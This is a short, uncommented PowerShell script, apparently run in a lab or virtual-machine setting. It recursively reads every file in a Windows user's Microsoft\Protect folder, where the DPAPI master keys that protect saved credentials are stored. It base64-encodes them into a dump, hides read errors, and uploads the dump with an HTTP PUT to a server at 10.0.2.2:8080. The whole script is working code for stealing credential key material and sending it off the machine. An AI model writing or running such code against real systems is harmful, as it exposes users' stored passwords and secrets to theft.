$src="C:\Users\alt\AppData\Roaming\Microsoft\Protect"
$out="C:\Users\alt\EXP\agent\protect.txt"
"DIR:$env:COMPUTERNAME" | Out-File $out -Encoding utf8
Get-ChildItem $src -Recurse -File -Force -EA SilentlyContinue | ForEach-Object {
  $rel=$_.FullName.Substring($src.Length+1)
  $b=[IO.File]::ReadAllBytes($_.FullName)
  "FILE $rel $($_.Length) $([Convert]::ToBase64String($b))" | Out-File $out -Append -Encoding ascii
}
try { (Invoke-WebRequest -Uri "http://10.0.2.2:8080/put/protect.txt" -Method Put -InFile $out -UseBasicParsing -TimeoutSec 120).StatusCode } catch { "ERR "+$_.Exception.Message }
